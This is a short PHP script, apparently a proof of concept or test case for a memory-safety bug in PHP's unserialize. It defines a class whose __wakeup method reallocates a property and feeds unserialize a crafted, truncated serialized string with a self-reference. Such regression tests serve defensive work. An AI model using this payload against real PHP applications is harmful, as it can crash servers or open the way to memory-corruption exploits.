<?php
class obj {
    var $ryat;
    function __wakeup() {
        $this->ryat = str_repeat('A', 0x112);
    }
}

$poc = 'O:8:"stdClass":1:{i:0;O:3:"obj":1:{s:4:"ryat";R:1;';
unserialize($poc);
?>
DONE
